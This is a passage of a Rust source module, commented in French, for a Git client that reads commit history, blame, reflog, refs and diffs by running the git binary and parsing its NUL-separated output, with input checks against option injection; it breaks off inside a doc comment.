//! Lecture de l'historique : commits (pour le graphe), refs, détails d'un commit et diff.
//!
//! Tout passe par le binaire `git` (cf. `git::run`) avec des sorties séparées par des
//! caractères de contrôle (`-z`, `%x1f`), jamais par des espaces : les messages et les
//! chemins peuvent contenir n'importe quoi d'autre.

use crate::git::{run, run_raw};
use serde::Serialize;
use std::path::Path;

/// Arbre vide de Git : sert de « parent » pour le diff d'un commit racine.
pub(crate) const EMPTY_TREE: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";
/// Au-delà, le diff d'un fichier est tronqué (l'interface le signale).
const MAX_DIFF_LINES: usize = 20_000;

/// Refuse tout ce qui n'est pas un SHA (abrégé ou complet) : évite qu'une valeur
/// commençant par `-` soit prise pour une option de git.
pub(crate) fn check_sha(sha: &str) -> Result<(), String> {
    if (4..=64).contains(&sha.len()) && sha.chars().all(|c| c.is_ascii_hexdigit()) {
        Ok(())
    } else {
        Err("invalid_sha".into())
    }
}

pub(crate) fn check_dir(path: &Path) -> Result<(), String> {
    if path.is_dir() { Ok(()) } else { Err("path_not_found".into()) }
}

// ---------------------------------------------------------------------------
// Log
// ---------------------------------------------------------------------------

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Commit {
    pub sha: String,
    pub parents: Vec<String>,
    pub author: String,
    pub email: String,
    /// Date d'auteur, en secondes depuis l'epoch Unix.
    pub time: i64,
    pub subject: String,
}

/// Champs séparés par NUL, le seul caractère qu'un auteur ou un titre ne peut pas contenir : avec
/// un autre, un commit forgerait l'entrée d'un autre.
const LOG_FORMAT: &str = "--format=%H%x00%P%x00%an%x00%ae%x00%at%x00%s";
const LOG_FIELDS: usize = 6;

/// Une page de l'historique de toutes les refs (hors stash et notes, qui ne sont pas de
/// l'historique ; `--exclude` doit précéder `--all`), du plus récent au plus ancien.
/// `--date-order` garantit qu'un commit apparaît toujours avant ses parents, ce dont le
/// calcul des lanes a besoin.
pub fn log(path: &Path, skip: u32, limit: u32) -> Result<Vec<Commit>, String> {
    check_dir(path)?;
    let skip = format!("--skip={skip}");
    let limit = format!("--max-count={limit}");
    let out = run(
        Some(path),
        &["log", "--exclude=refs/stash", "--exclude=refs/notes/*", "--all", "--date-order", "-z", LOG_FORMAT, &skip, &limit],
    );
    // Dépôt sans aucun commit : `--all` ne trouve aucune ref, la sortie est simplement vide.
    Ok(parse_log(&out?))
}

/// Sortie de `log -z` avec [`LOG_FORMAT`] : `LOG_FIELDS` champs par commit.
fn parse_log(out: &str) -> Vec<Commit> {
    out.split('\0').collect::<Vec<_>>().chunks(LOG_FIELDS).filter_map(parse_commit).collect()
}

/// Un commit, depuis ses champs ; le titre, dernier, peut manquer (blancs de fin retirés).
fn parse_commit(f: &[&str]) -> Option<Commit> {
    let sha = f.first()?.trim_start_matches('\n');
    check_sha(sha).ok()?;
    Some(Commit {
        sha: sha.to_string(),
        parents: f.get(1)?.split_whitespace().map(str::to_string).collect(),
        author: cut(f.get(2)?, 200),
        email: cut(f.get(3)?, 320),
        time: f.get(4)?.parse().unwrap_or(0),
        subject: cut(f.get(5).copied().unwrap_or(""), 1000),
    })
}

/// `text` limité à `max` caractères : git ne borne ni un sujet ni un nom d'auteur, et la liste
/// garde ceux de milliers de commits.
fn cut(text: &str, max: usize) -> String {
    match text.char_indices().nth(max) {
        Some((i, _)) => format!("{}…", &text[..i]),
        None => text.to_string(),
    }
}

/// Commits des branches locales, et de `head` (HEAD détachée), depuis `time` (date de commit, en
/// secondes), `limit` au plus.
pub(crate) fn branches_since(path: &Path, head: Option<&str>, time: i64, limit: u32) -> Result<Vec<Commit>, String> {
    let (since, limit) = (format!("--since=@{time} +0000"), format!("--max-count={limit}"));
    let mut args = vec!["log", "--branches", "-z", LOG_FORMAT, &since, &limit];
    args.extend(head);
    Ok(parse_log(&run(Some(path), &args)?))
}

// ---------------------------------------------------------------------------
// Recherche dans les modifications
// ---------------------------------------------------------------------------

const SEARCH_LIMIT: u32 = 200;

/// Commits (de toutes les branches) qui ajoutent ou retirent `text` : `git log -S` (nombre
/// d'occurrences qui change), ou `-G` si `regex` (lignes modifiées qui correspondent à
/// l'expression). `file` : limité à ce chemin (fichier ou dossier), suivi littéralement.
pub fn search_changes(path: &Path, text: &str, regex: bool, file: Option<&str>) -> Result<Vec<Commit>, String> {
    check_dir(path)?;
    if text.is_empty() {
        return Err("search_empty".into());
    }
    let pickaxe = format!("{}{text}", if regex { "-G" } else { "-S" });
    let limit = format!("--max-count={SEARCH_LIMIT}");
    let mut args = vec!["--literal-pathspecs", "log", "--exclude=refs/stash", "--exclude=refs/notes/*", "--all", "--date-order", "-z", LOG_FORMAT, &limit, &pickaxe, "--"];
    if let Some(f) = file.filter(|f| !f.is_empty()) {
        args.push(f);
    }
    match run(Some(path), &args) {
        Ok(out) => Ok(parse_log(&out)),
        Err(e) if regex && (e.contains("Invalid regular expression") || e.contains("invalid regex") || e.contains("regcomp")) => Err("search_bad_regex".into()),
        // Dépôt sans commit : rien à chercher.
        Err(e) if e.contains("does not have any commits") || e.contains("bad default revision") => Ok(vec![]),
        Err(e) => Err(e),
    }
}

/// Un auteur de l'historique (toutes branches), pour filtrer le graphe.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Author {
    /// Identifiant pour [`author_commits`] : l'e-mail, ou `<>` suivi du nom quand il n'y en a pas.
    pub id: String,
    pub name: String,
    pub email: String,
    /// Nombre de commits.
    pub count: u32,
}

/// Auteurs de l'historique (toutes branches, `.mailmap` appliqué), du plus actif au moins actif ;
/// regroupés par e-mail (sans casse), avec le nom le plus fréquent ; sans e-mail, par nom.
pub fn authors(path: &Path) -> Result<Vec<Author>, String> {
    check_dir(path)?;
    let out = match run(Some(path), &["log", "--exclude=refs/stash", "--exclude=refs/notes/*", "--all", "--format=%aN%x1f%aE"]) {
        Ok(out) => out,
        Err(e) if e.contains("does not have any commits") || e.contains("bad default revision") => return Ok(vec![]),
        Err(e) => return Err(e),
    };
    // e-mail → (nombre de commits, noms et leurs comptes).
    let mut by_email: std::collections::HashMap<String, (u32, String, std::collections::HashMap<String, u32>)> = Default::default();
    for line in out.lines() {
        let Some((name, email)) = line.split_once('\x1f') else { continue };
        // Sans e-mail : un auteur par nom (sinon tous ceux sans adresse seraient réunis).
        // Sans casse, comme le filtre (`-i`).
        let key = if email.trim().is_empty() { format!("{NO_EMAIL}{}", name.to_lowercase()) } else { email.to_lowercase() };
        let e = by_email.entry(key).or_insert_with(|| (0, email.to_string(), Default::default()));
        e.0 += 1;
        *e.2.entry(name.to_string()).or_default() += 1;
    }
    let mut list: Vec<Author> = by_email
        .into_values()
        .map(|(count, email, names)| {
            let name = names.into_iter().max_by(|a, b| a.1.cmp(&b.1).then(b.0.cmp(&a.0))).map(|(n, _)| n).unwrap_or_default();
            let id = if email.trim().is_empty() { format!("{NO_EMAIL}{name}") } else { email.clone() };
            Author { id, name, email, count }
        })
        .collect();
    list.sort_by(|a, b| b.count.cmp(&a.count).then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase())));
    Ok(list)
}

/// Au plus, commits d'auteurs renvoyés pour le filtre du graphe.
const AUTHOR_LIMIT: u32 = 50_000;

/// Début de l'identifiant d'un auteur sans e-mail (suivi de son nom) : une adresse lue entre
/// `<` et `>` ne peut pas le contenir.
const NO_EMAIL: &str = "<>";

/// Texte à chercher tel quel dans une expression régulière de base (celle de `--author`).
fn regex_literal(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for ch in s.chars() {
        if matches!(ch, '\\' | '.' | '[' | ']' | '*' | '^' | '$') {
            out.push('\\');
        }
        out.push(ch);
    }
    out
}

/// SHA des commits (toutes branches) de ces auteurs (identifiants de [`Author`]) : par e-mail
/// (sans casse), ou par nom pour un auteur sans e-mail.
pub fn author_commits(path: &Path, ids: &[String]) -> Result<Vec<String>, String> {
    check_dir(path)?;
    let ids: Vec<&str> = ids.iter().map(|e| e.trim()).filter(|e| !e.is_empty() && *e != NO_EMAIL).collect();
    if ids.is_empty() {
        return Ok(vec![]);
    }
    let limit = format!("--max-count={AUTHOR_LIMIT}");
    // `<e-mail>` : pas une partie d'une autre adresse ; sans e-mail, l'identité entière `Nom <>`.
    let patterns: Vec<String> = ids
        .iter()
        .map(|id| match id.strip_prefix(NO_EMAIL) {
            Some(name) => format!("--author=^{} <>$", regex_literal(name)),
            None => format!("--author=<{}>", regex_literal(id)),
        })
        .collect();
    // Expression de base imposée : `grep.patternType` de l'utilisateur changerait le sens des motifs.
    let mut args: Vec<&str> = vec!["log", "--exclude=refs/stash", "--exclude=refs/notes/*", "--all", "--basic-regexp", "-i", "--format=%H", &limit];
    args.extend(patterns.iter().map(String::as_str));
    match run(Some(path), &args) {
        Ok(out) => Ok(out.lines().map(str::to_string).filter(|l| !l.is_empty()).collect()),
        Err(e) if e.contains("does not have any commits") || e.contains("bad default revision") => Ok(vec![]),
        Err(e) => Err(e),
    }
}

/// Fichiers d'un commit où `text` apparaît ou disparaît (même règle que [`search_changes`],
/// par rapport au premier parent), pour montrer le diff de la recherche à côté des résultats.
pub fn search_files(path: &Path, sha: &str, text: &str, regex: bool, file: Option<&str>) -> Result<Vec<FileChange>, String> {
    check_dir(path)?;
    check_sha(sha)?;
    if text.is_empty() {
        return Err("search_empty".into());
    }
    let pickaxe = format!("{}{text}", if regex { "-G" } else { "-S" });
    let mut args = vec!["--literal-pathspecs", "diff-tree", "-r", "-M", "-z", "--root", "--no-commit-id", "--name-status", "--no-ext-diff", "--ignore-submodules=none", &pickaxe, sha, "--"];
    if let Some(f) = file.filter(|f| !f.is_empty()) {
        args.push(f);
    }
    match run_raw(Some(path), &args) {
        Ok(out) => Ok(parse_name_status(&out)),
        Err(e) if regex && (e.contains("Invalid regular expression") || e.contains("invalid regex") || e.contains("regcomp")) => Err("search_bad_regex".into()),
        Err(e) => Err(e),
    }
}

// ---------------------------------------------------------------------------
// Historique d'un fichier
// ---------------------------------------------------------------------------

const FILE_HISTORY_LIMIT: u32 = 500;

/// Un commit qui touche le fichier, avec ce qu'il lui a fait (chemin à ce commit, ancien
/// chemin s'il a été renommé).
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct FileHistoryEntry {
    pub commit: Commit,
    pub change: FileChange,
}

/// Commits de la branche courante (HEAD) qui modifient `file`, du plus récent au plus ancien,
/// en suivant ses renommages (`--follow`). Les fusions qui ne le changent pas sont omises.
pub fn file_history(path: &Path, file: &str) -> Result<Vec<FileHistoryEntry>, String> {
    check_dir(path)?;
    if file.is_empty() {
        return Err("path_not_found".into());
    }
    let limit = format!("--max-count={FILE_HISTORY_LIMIT}");
    let args = ["--literal-pathspecs", "log", "--follow", "-M", "-z", "--name-status", "--no-ext-diff", "--ignore-submodules=none", LOG_FORMAT, &limit, "HEAD", "--", file];
    match run_raw(Some(path), &args) {
        Ok(out) => Ok(parse_file_history(&out)),
        // Dépôt sans commit : pas encore d'historique.
        Err(e) if e.contains("does not have any commits") || e.contains("bad default revision") || e.contains("unknown revision") => Ok(vec![]),
        Err(e) => Err(e),
    }
}

/// SHA des commits (toutes branches) qui touchent `file` (un fichier ou un dossier), pour les
/// mettre en avant dans le graphe, au-delà des commits chargés.
pub fn file_commits(path: &Path, file: &str) -> Result<Vec<String>, String> {
    check_dir(path)?;
    if file.is_empty() || file.starts_with('-') {
        return Err("path_not_found".into());
    }
    let limit = format!("--max-count={}", 50_000);
    let args = ["--literal-pathspecs", "log", "--exclude=refs/stash", "--exclude=refs/notes/*", "--all", "--format=%H", &limit, "--", file];
    match run(Some(path), &args) {
        Ok(out) => Ok(out.lines().map(str::to_string).filter(|l| !l.is_empty()).collect()),
        Err(e) if e.contains("does not have any commits") || e.contains("bad default revision") => Ok(vec![]),
        Err(e) => Err(e),
    }
}

/// Commits d'une branche (ou d'un tag) : tous ceux qu'elle contient, pour la mettre en avant dans
/// le graphe (les autres estompés). `full` : nom complet de la ref (`refs/heads/…`).
pub fn ref_commits(path: &Path, full: &str) -> Result<Vec<String>, String> {
    check_dir(path)?;
    if !full.starts_with("refs/") || full.contains("..") {
        return Err("ref_not_found".into());
    }
    let limit = format!("--max-count={}", 50_000);
    let out = run(Some(path), &["log", "--format=%H", &limit, "--end-of-options", full, "--"]).map_err(|e| {
        if e.contains("unknown revision") || e.contains("bad revision") || e.contains("ambiguous argument") {
            "ref_not_found".to_string()
        } else {
            e
        }
    })?;
    Ok(out.lines().map(str::to_string).filter(|l| !l.is_empty()).collect())
}

/// Sortie de `log -z --name-status` : les champs de chaque commit (`LOG_FORMAT`), puis l'état et
/// le chemin du fichier (deux chemins pour un renommage). Un commit sans fichier est omis.
fn parse_file_history(out: &str) -> Vec<FileHistoryEntry> {
    let tokens: Vec<&str> = out.split('\0').collect();
    let mut entries = Vec::new();
    let mut i = 0;
    while i < tokens.len() {
        // Entre deux commits : séparateurs vides.
        if tokens[i].trim_start_matches('\n').is_empty() {
            i += 1;
            continue;
        }
        let Some(commit) = tokens.get(i..i + LOG_FIELDS).and_then(parse_commit) else { break };
        i += LOG_FIELDS;
        while tokens.get(i).is_some_and(|t| t.trim_start_matches('\n').is_empty()) {
            i += 1;
        }
        // Un état (`M`, `R100`…), pas le SHA du commit suivant.
        let status = tokens.get(i).map(|t| t.trim_start_matches('\n')).filter(|t| check_sha(t).is_err());
        let Some(status) = status else { continue };
        let paths = if status.starts_with(['R', 'C']) { 2 } else { 1 };
        let Some(files) = tokens.get(i + 1..i + 1 + paths) else { break };
        i += 1 + paths;
        let raw = std::iter::once(status).chain(files.iter().copied()).collect::<Vec<_>>().join("\0");
        if let Some(change) = parse_name_status(&raw).into_iter().next() {
            entries.push(FileHistoryEntry { commit, change });
        }
    }
    entries
}

// ---------------------------------------------------------------------------
// Blame
// ---------------------------------------------------------------------------

/// Commit d'origine d'au moins une ligne du blame.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct BlameCommit {
    /// Que des zéros pour les lignes pas encore commitées (copie de travail).
    pub sha: String,
    pub author: String,
    pub email: String,
    pub time: i64,
    pub summary: String,
    /// Chemin du fichier dans ce commit (différent après un renommage).
    pub filename: String,
    /// Commit d'avant qui avait ces lignes, et le chemin du fichier là-bas (`previous` de
    /// `git blame --porcelain`) ; absent pour le commit qui a créé le fichier.
    pub previous: Option<BlamePrevious>,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct BlamePrevious {
    pub sha: String,
    pub filename: String,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct BlameLine {
    pub sha: String,
    /// Numéro de la ligne dans le commit d'origine.
    pub orig: u32,
    pub text: String,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Blame {
    /// Chaque commit une fois, dans l'ordre de leur première ligne.
    pub commits: Vec<BlameCommit>,
    pub lines: Vec<BlameLine>,
    /// Plus de `MAX_DIFF_LINES` lignes : la suite n'est pas montrée.
    pub truncated: bool,
}

/// Origine de chaque ligne de `file` : au commit `rev`, ou dans la copie de travail (`None`,
/// lignes pas encore commitées comprises). `git blame --porcelain`.
pub fn blame(path: &Path, file: &str, rev: Option<&str>) -> Result<Blame, String> {
    check_dir(path)?;
    if file.is_empty() {
        return Err("path_not_found".into());
    }
    let mut args = vec!["--literal-pathspecs", "blame", "--porcelain"];
    if let Some(rev) = rev {
        check_sha(rev)?;
        args.push(rev);
    }
    args.extend(["--", file]);
    let out = run_raw(Some(path), &args).map_err(|e| {
        // Absent au commit, non suivi, ou supprimé de la copie de travail (« Cannot lstat »).
        let missing = ["no such path", "no such ref", "does not have any commits", "Cannot lstat"];
        if missing.iter().any(|m| e.contains(m)) { "blame_no_file".to_string() } else { e }
    })?;
    Ok(parse_blame(&out))
}

fn parse_blame(out: &str) -> Blame {
    let mut commits: Vec<BlameCommit> = vec![];
    let mut lines = vec![];
    let mut truncated = false;
    let mut current: Option<(String, u32)> = None;
    for line in out.split('\n') {
        if let Some(text) = line.strip_prefix('\t') {
            let Some((sha, orig)) = current.take() else { continue };
            if lines.len() >= MAX_DIFF_LINES {
                truncated = true;
                break;
            }
            lines.push(BlameLine { sha, orig, text: text.trim_end_matches('\r').to_string() });
            continue;
        }
        let mut words = line.split(' ');
        let first = words.next().unwrap_or("");
        // SHA-1 (40) ou SHA-256 (64) : seules les lignes d'en-tête commencent ainsi.
        if (first.len() == 40 || first.len() == 64) && first.chars().all(|c| c.is_ascii_hexdigit()) {
            let orig = words.next().and_then(|n| n.parse().ok()).unwrap_or(0);
            if !commits.iter().any(|c| c.sha == first) {
                commits.push(BlameCommit {
                    sha: first.into(),
                    author: String::new(),
                    email: String::new(),
                    time: 0,
                    summary: String::new(),
                    filename: String::new(),
                    previous: None,
                });
            }
            current = Some((first.into(), orig));
            continue;
        }
        let Some((sha, _)) = &current else { continue };
        let Some(c) = commits.iter_mut().find(|c| &c.sha == sha) else { continue };
        let value = line.split_once(' ').map(|(_, v)| v).unwrap_or("");
        match first {
            "author" => c.author = value.into(),
            "author-mail" => c.email = value.trim_start_matches('<').trim_end_matches('>').into(),
            "author-time" => c.time = value.parse().unwrap_or(0),
            "summary" => c.summary = value.into(),
            "filename" => c.filename = value.into(),
            "previous" => {
                c.previous = value.split_once(' ').map(|(sha, filename)| BlamePrevious { sha: sha.into(), filename: filename.into() });
            }
            _ => {}
        }
    }
    Blame { commits, lines, truncated }
}

// ---------------------------------------------------------------------------
// Reflog
// ---------------------------------------------------------------------------

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ReflogEntry {
    /// Commit où était la ref après cette opération.
    pub sha: String,
    /// Opération (`commit`, `checkout`, `reset`, `rebase (finish)`, `pull`…).
    pub action: String,
    /// Le reste du message du reflog (`moving from main to x`, sujet du commit…).
    pub message: String,
    /// Date de l'opération (secondes Unix), pas celle du commit.
    pub time: i64,
    /// Sujet du commit.
    pub subject: String,
}

const REFLOG_LIMIT: u32 = 500;

/// Positions passées de HEAD (`refname = "HEAD"`) ou d'une branche locale, de la plus récente
/// à la plus ancienne : de quoi retrouver un commit perdu (reset, rebase, branche supprimée).
pub fn reflog(path: &Path, refname: &str) -> Result<Vec<ReflogEntry>, String> {
    check_dir(path)?;
    let full = if refname == "HEAD" {
        "HEAD".to_string()
    } else {
        if refname.is_empty() || refname.starts_with('-') {
            return Err("invalid_branch_name".into());
        }
        let full = format!("refs/heads/{refname}");
        run(Some(path), &["rev-parse", "-q", "--verify", &full]).map_err(|_| "branch_not_found".to_string())?;
        full
    };
    let limit = format!("--max-count={REFLOG_LIMIT}");
    // `%gd` avec `--date=unix` : `HEAD@{1700000000}`, la date de l'entrée du reflog.
    let out = match run(Some(path), &["log", "-g", "-z", "--date=unix", "--format=%H%x1f%gd%x1f%gs%x1f%s", &limit, &full, "--"]) {
        Ok(out) => out,
        // Dépôt sans commit, ou ref sans reflog : rien à montrer.
        Err(_) => return Ok(vec![]),
    };
    Ok(out
        .split('\0')
        .filter_map(|rec| {
            let rec = rec.trim_start_matches('\n');
            if rec.is_empty() {
                return None;
            }
            let mut f = rec.splitn(4, '\x1f');
            let sha = f.next()?.to_string();
            let selector = f.next()?;
            let time = selector.rsplit_once('{').and_then(|(_, t)| t.trim_end_matches('}').parse().ok()).unwrap_or(0);
            let gs = f.next().unwrap_or("");
            let (action, message) = match gs.split_once(": ") {
                Some((a, m)) => (a.to_string(), m.to_string()),
                None => (gs.to_string(), String::new()),
            };
            Some(ReflogEntry { sha, action, message, time, subject: f.next().unwrap_or("").to_string() })
        })
        .collect())
}

// ---------------------------------------------------------------------------
// Refs
// ---------------------------------------------------------------------------

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct GitRef {
    /// Nom complet (`refs/heads/main`), unique.
    pub name: String,
    /// Nom court affiché (`main`, `origin/main`, `v1.0`).
    pub short: String,
    /// "local" | "remote" | "tag"
    pub kind: String,
    /// Commit pointé (déréférencé pour les tags annotés).
    pub target: String,
    /// Branche distante suivie (branches locales uniquement).
    pub upstream: Option<String>,
    pub ahead: u32,
    pub behind: u32,
    /// L'upstream configuré n'existe plus.
    pub gone: bool,
}

#[derive(Serialize, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct RefsInfo {
    /// Commit courant (`None` si dépôt sans commit).
    pub head: Option<String>,
    /// Branche courante (`None` si HEAD détachée).
    pub head_branch: Option<String>,
    pub refs: Vec<GitRef>,
    /// Nombre d'entrées dans la pile de stash.
    pub stashes: u32,
    /// Dernier stash s'il vient de l'auto-stash (pas encore réappliqué).
    pub autostash: Option<crate::branches::AutoStash>,
    /// Remotes du dépôt, avec leur URL (même sans branche récupérée).
    pub remotes: Vec<crate::remotes::Remote>,
    /// Clone léger (`--depth`) : condensé de la liste des commits dont les parents manquent (il
    /// change quand on en récupère) ; `None` si l'historique est complet.
    pub shallow: Option<String>,
}

/// Clone léger : condensé de `<git-common-dir>/shallow`, où git tient la liste des commits coupés.
pub fn shallow(path: &Path) -> Option<String> {
    // Cas courant sans lancer git (relu à chaque actualisation) ; worktree, submodule : git dit où.
    let dir = path.join(".git");
    let file = if dir.is_dir() { dir.join("shallow") } else { path.join(run(Some(path), &["rev-parse", "--git-path", "shallow"]).ok()?.trim()) };
    let list = std::fs::read_to_string(file).ok().filter(|l| !l.trim().is_empty())?;
    Some(fingerprint(&list))
}

pub fn refs(path: &Path) -> Result<RefsInfo, String> {
    check_dir(path)?;
    let out = run(
        Some(path),
        &[
            "for-each-ref",
            "--format=%(refname)%00%(refname:short)%00%(objectname)%00%(*objectname)%00%(upstream:short)%00%(upstream:track)",
            "refs/heads",
            "refs/remotes",
            "refs/tags",
        ],
    )?;
    let (stashes, autostash) = crate::branches::stash_info(path);
    Ok(RefsInfo {
        head: run(Some(path), &["rev-parse", "-q", "--verify", "HEAD"]).ok(),
        head_branch: crate::branches::current_branch(path),
        refs: parse_refs(&out),
        stashes,
        autostash,
        remotes: crate::remotes::list(path),
        shallow: shallow(path),
    })
}

fn parse_refs(out: &str) -> Vec<GitRef> {
    out.lines()
        .filter_map(|line| {
            let f: Vec<&str> = line.split('\0').collect();
            if f.len() < 6 {
                return None;
            }
            let name = f[0];
            let kind = if name.starts_with("refs/heads/") {
                "local"
            } else if name.starts_with("refs/remotes/") {
                // `origin/HEAD` n'est qu'un alias de la branche par défaut.
                if name.ends_with("/HEAD") {
                    return None;
                }
                "remote"
            } else {
                "tag"
            };
            let (ahead, behind, gone) = parse_track(f[5]);
            Some(GitRef {
                name: name.to_string(),
                short: f[1].to_string(),
                kind: kind.to_string(),
                target: if f[3].is_empty() { f[2] } else { f[3] }.to_string(),
                upstream: (!f[4].is_empty()).then(|| f[4].to_string()),
                ahead,
                behind,
                gone,
            })
        })
        .collect()
}

/// `[ahead 2, behind 1]`, `[ahead 2]`, `[gone]` ou vide.
fn parse_track(s: &str) -> (u32, u32, bool) {
    let s = s.trim_matches(|c| c == '[' || c == ']');
    let (mut ahead, mut behind) = (0, 0);
    for part in s.split(", ") {
        if let Some(n) = part.strip_prefix("ahead ") {
            ahead = n.parse().unwrap_or(0);
        } else if let Some(n) = part.strip_prefix("behind ") {
            behind = n.parse().unwrap_or(0);
        }
    }
    (ahead, behind, s == "gone")
}

// ---------------------------------------------------------------------------
// Détails d'un commit
// ---------------------------------------------------------------------------

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct FileChange {
    /// "A" ajouté, "M" modifié, "D" supprimé, "R" renommé, "C" copié, "T" type changé.
    pub status: String,
    pub path: String,
    /// Ancien chemin (renommage / copie).
    pub old_path: Option<String>,
}

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct CommitDetails {
    pub sha: String,
    pub parents: Vec<String>,
    pub author: String,
    pub email: String,
    pub time: i64,
    pub committer: String,
    pub committer_email: String,
    pub commit_time: i64,
    pub subject: String,
    pub body: String,
    /// Fichiers modifiés par rapport au premier parent (ou à l'arbre vide).
    pub files: Vec<FileChange>,
}

pub fn details(path: &Path, sha: &str) -> Result<CommitDetails, String> {
    check_dir(path)?;
    check_sha(sha)?;
    // Un commit, et lui seul : `git show` d'un blob rend son contenu brut, que son auteur aurait
    // écrit comme des champs, puis comme des options de `diff-tree`.
    let sha = &run(Some(path), &["rev-parse", "-q", "--verify", "--end-of-options", &format!("{sha}^{{commit}}")]).map_err(|_| "invalid_sha".to_string())?;
    check_sha(sha)?;
    let out = run(
        Some(path),
        &["show", "-s", "--format=%H%x00%P%x00%an%x00%ae%x00%at%x00%cn%x00%ce%x00%ct%x00%B", sha, "--"],
    )?;
    let f: Vec<&str> = out.splitn(9, '\0').collect();
    if f.len() < 9 {
        return Err("invalid_sha".into());
    }
    let parents: Vec<String> = f[1].split_whitespace().map(str::to_string).collect();
    for p in &parents {
        check_sha(p)?;
    }
    let message = f[8].trim();
    let (subject, body) = match message.split_once('\n') {
        Some((s, b)) => (s.trim().to_string(), b.trim().to_string()),
        None => (message.to_string(), String::new()),
    };
    let base = parents.first().map(String::as_str).unwrap_or(EMPTY_TREE);
    let raw = run_raw(
        Some(path),
        &["diff-tree", "-r", "-M", "-z", "--name-status", "--no-ext-diff", "--ignore-submodules=none", base, sha, "--"],
    )?;
    Ok(CommitDetails {
        sha: sha.to_string(),
        author: f[2].to_string(),
        email: f[3].to_string(),
        time: f[4].parse().unwrap_or(0),
        committer: f[5].to_string(),
        committer_email: f[6].to_string(),
        commit_time: f[7].parse().unwrap_or(0),
        subject,
        body,
        parents,
        files: parse_name_status(&raw),
    })
}

/// Sortie de `--name-status -z` : `M\0chemin\0` ou `R100\0ancien\0nouveau\0`.
pub(crate) fn parse_name_status(out: &str) -> Vec<FileChange> {
    let mut files = vec![];
    let mut it = out.split('\0').filter(|s| !s.is_empty());
    while let Some(st) = it.next() {
        let status = st.chars().next().unwrap_or('M').to_string();
        let Some(first) = it.next() else { break };
        if status == "R" || status == "C" {
            let Some(second) = it.next() else { break };
            files.push(FileChange { status, path: second.into(), old_path: Some(first.into()) });
        } else {
            files.push(FileChange { status, path: first.into(), old_path: None });
        }
    }
    files
}

// ---------------------------------------------------------------------------
// Diff d'un fichier
// ---------------------------------------------------------------------------

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct DiffLine {
    /// "+" ajout, "-" suppression, " " contexte.
    pub kind: String,
    pub old: Option<u32>,
    pub new: Option<u32>,
    pub text: String,
    /// Dernière ligne du fichier, sans fin de ligne (« \ No newline at end of file »).
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub no_eol: bool,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Hunk {
    /// En-tête complet : `@@ -1,3 +1,4 @@ fn main()`.
    pub header: String,
    pub lines: Vec<DiffLine>,
}

#[derive(Serialize, Debug, Default, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct FileDiff {
    pub binary: bool,
    /// Pointeur Git LFS : le diff porte sur le vrai fichier, montré comme un binaire
    /// (`binary` aussi), pas sur les trois lignes du pointeur.
    pub lfs: bool,
    /// Submodule (gitlink) : le commit enregistré avant et après, au lieu de deux lignes
    /// `Subproject commit …`.
    pub submodule: Option<SubmoduleChange>,
    pub truncated: bool,
    pub hunks: Vec<Hunk>,
    /// Empreinte de la sortie brute de git : renvoyée avec une sélection de lignes, elle
    /// garantit que le diff n'a pas changé entre l'affichage et l'action.
    pub fingerprint: String,
}

/// Changement d'un submodule : commit d'avant (`None` : ajouté) et d'après (`None` : retiré).
#[derive(Serialize, Debug, Default, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct SubmoduleChange {
    pub from: Option<String>,
    pub to: Option<String>,
    /// Copie de travail : le submodule a des modifications en cours (`-dirty`).
    pub dirty: bool,
}

/// Diff d'un fichier entre `sha` et son premier parent (ou l'arbre vide).
pub fn diff(path: &Path, sha: &str, file: &str, old_file: Option<&str>, ignore_ws: bool, full: bool) -> Result<FileDiff, String> {
    check_dir(path)?;
    check_sha(sha)?;
    let parent = run(Some(path), &["rev-parse", "-q", "--verify", &format!("{sha}^1")]).ok();
    if let Some(p) = &parent {
        check_sha(p)?;
    }
    let base = parent.as_deref().unwrap_or(EMPTY_TREE);
    // `--literal-pathspecs` : un nom de fichier contenant `*`, `?`, `[` ou commençant par `:`
    // désigne ce fichier, pas un motif.
    let mut args = vec!["--literal-pathspecs", "diff", "--no-color", "--no-ext-diff", "--no-textconv", "--ignore-submodules=none", "--submodule=short", "-M", "--unified=3"];
    push_ws(&mut args, ignore_ws);
    push_full(&mut args, full);
    args.extend([base, sha, "--"]);
    if let Some(old) = old_file {
        args.push(old);
    }
    args.push(file);
    let out = run_raw(Some(path), &args)?;
    Ok(parse_diff(&out))
}

// ---------------------------------------------------------------------------
// Ce qui part au push / arrive au pull
// ---------------------------------------------------------------------------

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct RangeChanges {
    /// Départ du diff cumulé : base commune de HEAD et de sa branche suivie (l'arbre vide
    /// si elles n'ont rien en commun).
    pub base: String,
    /// Bout de la plage : HEAD (push) ou la branche suivie, telle qu'au dernier fetch (pull).
    pub tip: String,
    /// Commits de la plage, du plus récent au plus ancien (au plus `RANGE_LIMIT`).
    pub commits: Vec<Commit>,
    pub files: Vec<FileChange>,
}

const RANGE_LIMIT: u32 = 500;

/// Commits et fichiers qui partent au push (`direction = "push"` : branche suivie..HEAD, ou
/// branche de base..HEAD sans branche suivie) ou arrivent au pull (`"pull"` : HEAD..branche suivie).
